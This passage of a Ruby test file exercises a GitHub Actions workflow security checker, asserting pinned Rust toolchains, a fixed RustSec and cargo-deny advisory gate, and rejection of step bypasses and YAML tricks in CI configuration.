  def test_ci_runs_on_main_pushes_and_pull_requests_but_not_pull_request_target
    ci = File.binread(File.join(__dir__, "..", ".github/workflows/ci.yml"))
    refute_includes ci, "pull_request_target"
    assert_match(/^  push:\n    branches: \[main\]$/m, ci)
    assert_match(/^  pull_request:\n    branches: \[main\]$/m, ci)
  end

  def test_candidate_ci_runs_the_pinned_locked_advisory_gate_for_both_workspaces
    ci = File.binread(File.join(__dir__, "..", ".github/workflows/ci.yml"))

    assert_equal 1, ci.scan("cargo install --locked cargo-deny@0.20.2").length
    refute_includes ci, "Swatinem/rust-cache"
    assert_equal 1, ci.scan("./scripts/check-rustsec.sh").length
    assert_equal 2, ci.scan("./scripts/check-cargo-cache-size.sh").length
    assert_equal 1, ci.scan(
      "cargo check --locked --workspace --all-targets --manifest-path desktop/Cargo.toml"
    ).length
    assert_equal 1, ci.scan("python3 -I scripts/test-check-rustsec-2024-0429.py").length
    assert_equal 1, ci.scan("./scripts/run-rustsec-2024-0429-regression.sh").length
    assert_equal 1, ci.scan(
      "cargo deny --locked --all-features --manifest-path Cargo.toml check -D warnings advisories licenses"
    ).length
    assert_equal 1, ci.scan(
      "cargo deny --locked --all-features --manifest-path desktop/Cargo.toml check -D warnings advisories licenses"
    ).length
    assert_equal 1, ci.scan('RUSTUP_TOOLCHAIN: "1.100.0"').length
  end

  def test_repository_toolchain_action_and_security_environment_share_one_pin
    version = WorkflowSecurityChecker::RUST_TOOLCHAIN_VERSION
    policy = WorkflowSecurityChecker::APPROVED_ACTIONS.fetch("dtolnay/rust-toolchain")
    source = File.binread(File.join(__dir__, "..", "rust-toolchain.toml"))

    assert_equal WorkflowSecurityChecker::TRUSTED_RUST_TOOLCHAIN_TOML, source
    assert_equal [version], policy.inputs.fetch("toolchain").literal_values
    assert_equal version,
                 WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_ENVIRONMENT.fetch("RUSTUP_TOOLCHAIN")
  end

  def test_required_rust_security_job_accepts_only_the_reviewed_gate
    assert_empty check_ci(rust_security_workflow)
  end

  def test_required_rust_security_job_rejects_every_command_omission
    WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_RUN_COMMANDS.each do |omitted|
      commands = WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_RUN_COMMANDS.reject { |command| command == omitted }
      errors = check_ci(rust_security_workflow(commands: commands))

      assert_error errors, "must run #{omitted.inspect} exactly once"
    end
  end

  def test_required_rust_security_job_rejects_duplicates_and_reordering
    commands = WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_RUN_COMMANDS
    duplicate = check_ci(rust_security_workflow(commands: [commands.first, *commands]))
    reordered = check_ci(rust_security_workflow(commands: commands.reverse))

    assert_error duplicate, "must run #{commands.first.inspect} exactly once"
    assert_error reordered, "run commands must match the reviewed order without extras"
  end

  def test_required_rust_security_job_has_no_trusted_command_after_cargo_check
    commands = WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_RUN_COMMANDS

    assert_equal "cargo check --locked --workspace --all-targets --manifest-path desktop/Cargo.toml",
                 commands.last
    assert_operator commands.index("./scripts/run-rustsec-2024-0429-regression.sh"), :<,
                    commands.index("./scripts/check-cargo-cache-size.sh")
    assert_operator commands.index("./scripts/check-cargo-cache-size.sh"), :<, commands.length - 1
  end

  def test_rust_security_job_has_no_cache_action_or_post_build_step
    workflow = rust_security_workflow

    refute_includes workflow, "Swatinem/rust-cache"
    assert_match(/cargo check --locked --workspace --all-targets --manifest-path desktop\/Cargo\.toml\n\z/,
                 workflow)
  end

  def test_rustsec_regression_wrapper_requires_one_exact_named_test
    test_name = "tests::rustsec_2024_0429_iterator_methods_keep_the_out_pointer"
    success = <<~OUTPUT
      running 1 test
      test #{test_name} ... ok

      test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s
    OUTPUT
    zero_tests = <<~OUTPUT
      running 0 tests

      test result: ok. 0 passed; 0 failed; 0 ignored; 0 measured; 1 filtered out; finished in 0.00s
    OUTPUT
    wrong_test = <<~OUTPUT
      running 1 test
      test tests::attacker_placeholder ... ok

      test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s
    OUTPUT

    stdout, stderr, status, arguments = run_rustsec_regression_wrapper(success)
    assert status.success?, stderr
    assert_includes stdout, "exactly one named test passed"
    assert_includes arguments, "--lib"
    assert_includes arguments, test_name
    assert_includes arguments, "--exact"

    [zero_tests, wrong_test].each do |output|
      _stdout, failure, failed_status, = run_rustsec_regression_wrapper(output)
      refute failed_status.success?
      assert_includes failure, "RUSTSEC-2024-0429 regression"
    end
  end

  def test_rustsec_regression_wrapper_rejects_arguments
    wrapper = File.join(__dir__, "run-rustsec-2024-0429-regression.sh")
    _stdout, stderr, status = Open3.capture3(wrapper, "--skip-count")

    assert_equal 2, status.exitstatus
    assert_includes stderr, "takes no arguments"
  end

  def test_required_rust_security_job_rejects_step_and_job_bypasses
    command = WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_RUN_COMMANDS.first
    %w[if continue-on-error env shell working-directory].each do |key|
      workflow = rust_security_workflow.sub(
        "      - run: #{command}\n",
        "      - run: #{command}\n        #{key}: false\n"
      )
      errors = check_ci(workflow)

      assert_error errors, "required Rust security step #{command.inspect} must contain only run"
    end

    %w[if needs strategy continue-on-error].each do |key|
      errors = check_ci(rust_security_workflow(job_lines: ["#{key}: false"]))
      assert_error errors, "contains bypass-capable or unsupported key #{key.inspect}"
    end
  end

  def test_required_rust_security_job_rejects_working_directory_overrides_at_every_scope
    inherited = check_ci(rust_security_workflow(
      workflow_lines: ["defaults:", "  run:", "    working-directory: agents"]
    ))
    assert_error inherited,
                 'job "rust-security" run steps must execute from the repository root and must not inherit workflow defaults.run.working-directory'

    job_local = check_ci(rust_security_workflow(
      job_lines: ["defaults:", "  run:", "    working-directory: agents"]
    ))
    assert_error job_local, 'job "rust-security" contains bypass-capable or unsupported key "defaults"'

    command = WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_RUN_COMMANDS.first
    step_local = check_ci(rust_security_workflow.sub(
      "      - run: #{command}\n",
      "      - run: #{command}\n        Working-Directory: agents\n"
    ))
    assert_error step_local, "required Rust security step #{command.inspect} must contain only run"
  end

  def test_required_rust_security_working_directory_override_cannot_hide_in_yaml_shapes
    duplicate = check_ci(rust_security_workflow(
      workflow_lines: [
        "defaults:",
        "  run:",
        "    working-directory: agents",
        "    working-directory: ."
      ]
    ))
    assert_error duplicate, 'duplicate mapping key "working-directory"'
    assert_error duplicate, "must not inherit workflow defaults.run.working-directory"

    aliased = check_ci(rust_security_workflow(
      workflow_lines: [
        "defaults:",
        "  run: &run-defaults",
        "    working-directory: agents",
        "copied-defaults: *run-defaults"
      ]
    ))
    assert_error aliased, "YAML anchors are not supported"
    assert_error aliased, "YAML aliases are not supported"
    assert_error aliased, "must not inherit workflow defaults.run.working-directory"
  end

  def test_required_rust_security_job_rejects_action_omissions_and_reordering
    workflow = rust_security_workflow
    checkout = "      - uses: actions/checkout@#{CHECKOUT_SHA} # v4.4.0\n" \
      "        with: { persist-credentials: false }\n"
    toolchain = "      - uses: dtolnay/rust-toolchain@#{RUST_TOOLCHAIN_SHA} # master\n" \
      "        with: { toolchain: 1.100.0, components: \"rustfmt, clippy\" }\n"

    omitted = check_ci(workflow.sub(checkout, ""))
    reordered = check_ci(workflow.sub(checkout, "").sub(toolchain, checkout + toolchain))

    assert_error omitted, "steps must match the reviewed pinned sequence without extras"
    assert_error reordered, "steps must match the reviewed pinned sequence without extras"
  end

  def test_required_rust_security_job_requires_disk_budget_environment
    errors = check_ci(rust_security_workflow.sub("      CARGO_INCREMENTAL: \"0\"\n", ""))
    assert_error errors, "environment must exactly pin Rust and disable debug info and incremental builds"
  end

  def test_required_rust_security_job_requires_trusted_rustup_toolchain
    missing = check_ci(rust_security_workflow.sub("      RUSTUP_TOOLCHAIN: \"1.100.0\"\n", ""))
    changed = check_ci(
      rust_security_workflow.sub('RUSTUP_TOOLCHAIN: "1.100.0"', 'RUSTUP_TOOLCHAIN: "candidate"')
    )

    assert_error missing, "environment must exactly pin Rust"
    assert_error changed, 'environment variable "RUSTUP_TOOLCHAIN"="candidate"'
  end

  def test_required_rust_security_job_requires_the_pinned_linux_runner
    errors = check_ci(rust_security_workflow(runs_on: "ubuntu-latest"))
    assert_error errors, 'job "rust-security" must run on ubuntu-24.04'
  end

  def test_advisory_policy_pins_its_exceptions_and_covers_transitive_findings
    expected = <<~TOML
      [advisories]
      # No maintained release exists for either crate; both arrive through
      # cedar-policy, object_store and iroh-relay. Drop these once upstream moves off them.
      ignore = [
          { id = "RUSTSEC-2026-0543", reason = "chrono is unmaintained with no successor release; pulled in by cedar-policy, object_store and iroh-relay" },
          { id = "RUSTSEC-2026-0542", reason = "humantime is unmaintained with no successor release; also pulled in by object_store" },
      ]
      unmaintained = "all"
      unsound = "all"

      [licenses]
      allow = [
          "0BSD",
          "AGPL-3.0-only",
          "AGPL-3.0-or-later",
          "Apache-2.0",
          "Apache-2.0 WITH LLVM-exception",
          "BSD-2-Clause",
          "BSD-3-Clause",
          "BSL-1.0",
          "CC0-1.0",
          "CDLA-Permissive-2.0",
          "ISC",
          "MIT",
          "MPL-2.0",
          "Unicode-3.0",
          "Unlicense",
          "Zlib",
      ]
    TOML

    assert_equal expected, File.binread(File.join(__dir__, "..", "deny.toml"))
  end

  private

  def run_rustsec_regression_wrapper(output)
    Dir.mktmpdir("rustsec-regression-wrapper") do |directory|
      cargo = File.join(directory, "cargo")
      arguments = File.join(directory, "arguments")
      File.write(cargo, <<~SH)
        #!/bin/sh
        printf '%s\n' "$@" >"$FAKE_CARGO_ARGUMENTS"
        printf '%s' "$FAKE_CARGO_OUTPUT"
      SH
      File.chmod(0o755, cargo)
      wrapper = File.join(__dir__, "run-rustsec-2024-0429-regression.sh")
      stdout, stderr, status = Open3.capture3(
        {
          "FAKE_CARGO_ARGUMENTS" => arguments,
          "FAKE_CARGO_OUTPUT" => output,
          "LC_ALL" => "C",
          "PATH" => "#{directory}:/usr/bin:/bin"
        },
        wrapper,
        unsetenv_others: true
      )
      return [stdout, stderr, status, File.exist?(arguments) ? File.readlines(arguments, chomp: true) : []]
    end
  end

  def postgres_workflow
    <<~YAML
      name: postgres service
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        rust:
          runs-on: ubuntu-latest
          services:
            postgres:
              image: #{WorkflowSecurityChecker::POSTGRES_SERVICE_IMAGE}
              env:
                POSTGRES_DB: postgres
                POSTGRES_USER: anastro_admin
                POSTGRES_PASSWORD: anastro-ci-admin-only
              ports:
                - "127.0.0.1:5432:5432"
              options: >-
                --health-cmd "pg_isready --username anastro_admin --dbname postgres"
                --health-interval 5s
                --health-timeout 5s
                --health-retries 12
                --health-start-period 5s
          steps:
            - name: Create SQLx test role
              run: >-
                psql --host=127.0.0.1 --port=5432 --username=anastro_admin --dbname=postgres
                --set=ON_ERROR_STOP=1
                --command="CREATE ROLE anastro_ci LOGIN CREATEDB PASSWORD 'anastro-ci-test-only';
                GRANT CREATE ON DATABASE postgres TO anastro_ci;
                GRANT SET ON PARAMETER anastro.migrations TO anastro_ci"
              env:
                PGPASSWORD: anastro-ci-admin-only
            - run: cargo test --workspace
              env:
                DATABASE_URL: #{WorkflowSecurityChecker::POSTGRES_DATABASE_URL}
    YAML
  end

  def rust_security_workflow(
    commands: WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_RUN_COMMANDS,
    runs_on: "ubuntu-24.04",
    job_lines: [],
    workflow_lines: []
  )
    steps = [
      "      - uses: actions/checkout@#{CHECKOUT_SHA} # v4.4.0",
      "        with: { persist-credentials: false }"
    ]
    commands.each do |command|
      steps << "      - run: #{command}"
      next unless command == WorkflowSecurityChecker::REQUIRED_RUST_SECURITY_RUN_COMMANDS[1]

      steps.concat([
        "      - uses: dtolnay/rust-toolchain@#{RUST_TOOLCHAIN_SHA} # master",
        '        with: { toolchain: 1.100.0, components: "rustfmt, clippy" }'
      ])
    end
    steps = steps.join("\n")
    <<~YAML
      name: ci
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      #{workflow_lines.join("\n")}
      jobs:
        rust-security:
          runs-on: #{runs_on}
          env:
            CARGO_PROFILE_DEV_DEBUG: "0"
            CARGO_PROFILE_TEST_DEBUG: "0"
            CARGO_INCREMENTAL: "0"
            RUSTUP_TOOLCHAIN: "1.100.0"
      #{job_lines.map { |line| "    #{line}" }.join("\n")}
          steps:
      #{steps}
    YAML
  end

  def workflow_with_run(runs_on: "ubuntu-latest", workflow_lines: [], job_lines: [], step_lines: [], run: "ruby scripts/test-check-github-actions.rb")
    lines = [
      "name: run context",
      "on: { push: { branches: [main] } }",
      "permissions: { contents: read }",
      *workflow_lines,
      "jobs:",
      "  test:",
      "    runs-on: #{runs_on}",
      *job_lines.map { |line| "    #{line}" },
      "    steps:",
      "      - run: #{run}",
      *step_lines.map { |line| "        #{line}" }
    ]
    "#{lines.join("\n")}\n"
  end

  def base_workflow(on: "{ push: { branches: [main] } }", permissions: "{ contents: read }")
    <<~YAML
      name: fixture
      on: #{on}
      permissions: #{permissions}
      jobs: {}
    YAML
  end

  def workflow_with_local_action(path = "actions/fixture")
    <<~YAML
      name: local action
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: $/#{path}
    YAML
  end

  def workflow_with_secure_local_action(inputs, environment: nil)
    environment_line = environment ? "    environment: #{environment}\n" : ""
    steps = inputs.map do |name, value|
      next "      - uses: $/actions/secure\n" unless name

      <<~YAML.gsub(/^/, "      ")
        - uses: $/actions/secure
          with:
            #{name}: #{value}
      YAML
    end.join
    <<~YAML + environment_line + "    steps:\n" + steps
      name: secure local action
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
    YAML
  end

  def write_secure_action(root, mode_default:)
    write_yaml(root, "actions/secure/action.yml", <<~YAML)
      name: secure fixture
      description: fixture
      inputs:
        mode:
          default: #{mode_default.dump}
        revision:
          default: pinned
        optional:
          required: true
        flag:
          default: "false"
      runs:
        using: node20
        main: index.js
    YAML
    write_yaml(root, "actions/secure/index.js", "console.log('secure fixture')\n")
  end

  def composite_action(target = nil)
    step = target ? "    - uses: $/#{target}\n" : "    []\n"
    <<~YAML + step
      name: composite
      description: fixture
      runs:
        using: composite
        steps:
    YAML
  end

  def node_action(*run_lines)
    <<~YAML + run_lines.map { |line| "  #{line}\n" }.join
      name: fixture
      description: fixture
      runs:
        using: node20
    YAML
  end

  def write_action_manifest(root, relative_path, name: "fixture")
    write_yaml(root, relative_path, <<~YAML)
      name: #{name}
      description: fixture
      runs:
        using: composite
        steps:
          - run: echo fixture
            shell: bash
    YAML
  end

  def local_input_policy(literal_values: [], expression_values: [])
    WorkflowSecurityChecker::ActionInputPolicy.new(
      literal_values: literal_values.freeze,
      expression_values: expression_values.freeze
    ).freeze
  end

  def local_action_policy(inputs)
    WorkflowSecurityChecker::LocalActionPolicy.new(
      step_keys: %w[uses with].freeze,
      inputs: inputs.freeze,
      job_environments: [].freeze
    ).freeze
  end

  def check(workflow, local_action_policies: TEST_LOCAL_ACTION_POLICIES)
    check_tree(local_action_policies: local_action_policies) do |root|
      write_yaml(root, ".github/workflows/fixture.yml", workflow)
    end
  end

  def check_ci(workflow)
    check_tree { |root| write_yaml(root, ".github/workflows/ci.yml", workflow) }
  end

  def release_workflow
    File.binread(File.join(__dir__, "..", ".github/workflows/release.yml"))
  end

  def check_release(workflow)
    check_tree { |root| write_yaml(root, ".github/workflows/release.yml", workflow) }
  end

  def mutate_release(original, replacement)
    changed = release_workflow.sub(original, replacement)
    refute_equal release_workflow, changed, "fixture mutation did not match #{original.inspect}"
    changed
  end

  def check_with_reusable_workflows(workflow, policies)
    checker = Class.new(WorkflowSecurityChecker) do
      define_method(:approved_reusable_workflows) { policies }
    end
    check_tree(checker: checker) { |root| write_yaml(root, ".github/workflows/fixture.yml", workflow) }
  end

  def approved_reusable_workflows
    {
      "owner/repository/.github/workflows/Release.yml" => {
        sha: SHA,
        permissions: { "contents" => "read" },
        with: { "channel" => "stable" },
        secrets: { "release-token" => "${{ secrets.RELEASE_TOKEN }}" }
      }
    }
  end

  def check_tree(checker: WorkflowSecurityChecker, local_action_policies: TEST_LOCAL_ACTION_POLICIES)
    Dir.mktmpdir("workflow-security-test") do |root|
      yield root
      return checker.new(root, local_action_policies: local_action_policies).check
    end
  end

  def with_git_repository(workflow: base_workflow)
    Dir.mktmpdir("workflow-security-repository") do |root|
      git(root, "init", "--quiet")
      write_yaml(root, ".github/workflows/fixture.yml", workflow)
      write_yaml(root, "rust-toolchain.toml", WorkflowSecurityChecker::TRUSTED_RUST_TOOLCHAIN_TOML)
      git_commit(root)
      yield root
    end
  end

  def git_commit(root)
    git(root, "add", "--all")
    git(root, "commit", "--quiet", "-m", "fixture")
  end

  def git(root, *arguments)
    stdout, stderr, status = Open3.capture3(
      { "LC_ALL" => "C", "PATH" => "/usr/bin:/bin" },
      RepositoryWorkflowSecurityChecker::GIT,
      "-C", root,
      "-c", "core.hooksPath=/dev/null",
      "-c", "user.name=Workflow Security Test",
      "-c", "user.email=workflow-security@example.invalid",
      *arguments,
      unsetenv_others: true,
      binmode: true
    )
    raise "git #{arguments.join(' ')} failed: #{stderr}" unless status.success?

    stdout
  end

  def git_with_input(root, *arguments, stdin_data:)
    stdout, stderr, status = Open3.capture3(
      { "LC_ALL" => "C", "PATH" => "/usr/bin:/bin" },
      RepositoryWorkflowSecurityChecker::GIT,
      "-C", root,
      "-c", "core.hooksPath=/dev/null",
      "-c", "user.name=Workflow Security Test",
      "-c", "user.email=workflow-security@example.invalid",
      *arguments,
      stdin_data: stdin_data,
      unsetenv_others: true,
      binmode: true
    )
    raise "git #{arguments.join(' ')} failed: #{stderr}" unless status.success?

    stdout
  end

  def commit_with_node_executable_mode(root, mode)
    github = git(root, "rev-parse", "HEAD:.github").strip
    manifest = git(root, "rev-parse", "HEAD:actions/fixture/action.yml").strip
    executable = git(root, "rev-parse", "HEAD:actions/fixture/index.js").strip
    fixture = write_raw_tree(root, [
      ["100644", "action.yml", manifest],
      [mode, "index.js", executable]
    ])
    actions = write_raw_tree(root, [["40000", "fixture", fixture]])
    tree = write_raw_tree(root, [["40000", ".github", github], ["40000", "actions", actions]])
    parent = git(root, "rev-parse", "HEAD").strip
    commit = git_with_input(root, "commit-tree", tree, "-p", parent, stdin_data: "special mode\n").strip
    git(root, "update-ref", "HEAD", commit)
  end

  def write_raw_tree(root, entries)
    body = entries.sort_by { |_mode, name, _object| name.b }.each_with_object(+"".b) do |(mode, name, object), raw|
      raw << "#{mode} #{name}\0".b << [object].pack("H*")
    end
    git_with_input(
      root,
      "hash-object", "-t", "tree", "--literally", "-w", "--stdin",
      stdin_data: body
    ).strip
  end

  def check_with_trace(root, method_name)
    triggered = false
    trace = nil
    trace = TracePoint.new(:call) do |event|
      next unless event.defined_class == WorkflowSecurityChecker && event.method_id == method_name
      next if triggered

      trace.disable { triggered = yield event }
    end

    errors = trace.enable { WorkflowSecurityChecker.new(root).check }
    [errors, triggered]
  ensure
    trace&.disable
  end

  # Linux filesystems need not update an opened inode's fingerprint when its
  # directory entry is renamed. Model that behavior on every test platform.
  def keep_open_descriptor_fingerprint_stable(event)
    io = event.binding.local_variable_get(:io)
    opened = event.binding.local_variable_get(:opened)
    io.define_singleton_method(:stat) { opened }
  end

  def write_yaml(root, relative_path, contents)
    path = File.join(root, relative_path)
    FileUtils.mkdir_p(File.dirname(path))
    File.write(path, contents)
  end
  def pad_source(workflow, bytes)
    padding = bytes - workflow.bytesize
    raise "fixture is too large" if padding < 2

    workflow + "#" + ("x" * (padding - 2)) + "\n"
  end

  def workflow_with_scalar(bytes)
    "#{base_workflow}metadata: #{"x" * bytes}\n"
  end

  def workflow_with_node_count(target)
    prefix = "#{base_workflow}many: ["
    baseline = ast_node_count("#{prefix}]\n")
    source = "#{prefix}#{(["null"] * (target - baseline)).join(",")}]\n"
    raise "node fixture has #{ast_node_count(source)} nodes, expected #{target}" unless ast_node_count(source) == target

    source
  end

  def workflow_with_nesting(target)
    # The workflow root is the first collection; the nested sequence supplies the rest.
    sequence_depth = target - 1
    "#{base_workflow}nested: #{"[" * sequence_depth}null#{"]" * sequence_depth}\n"
  end

  def ast_node_count(source)
    count = 0
    stack = [Psych.parse_stream(source)]
    until stack.empty?
      node = stack.pop
      count += 1
      children = node.respond_to?(:children) ? node.children : nil
      children.each { |child| stack << child } if children
    end
    count
  end

  def scalar_byte_count(source)
    bytes = 0
    stack = [Psych.parse_stream(source)]
    until stack.empty?
      node = stack.pop
      bytes += node.value.bytesize if node.is_a?(Psych::Nodes::Scalar)
      children = node.respond_to?(:children) ? node.children : nil
      children.each { |child| stack << child } if children
    end
    bytes
  end

  def scan_command(command)
    RunCommandScanner.new(WorkflowSecurityChecker::SHA_256_IMAGE).scan(command)
  end

  def assert_scan_error(command, message)
    errors = scan_command(command)
    assert errors.any? { |error| error.include?(message) }, "expected #{message.inspect} for #{command.inspect}, got:\n#{errors.join("\n")}"
  end

  def assert_error(errors, message)
    assert errors.any? { |error| error.b.include?(message.b) }, "expected #{message.inspect} in:\n#{errors.join("\n")}"
  end
end
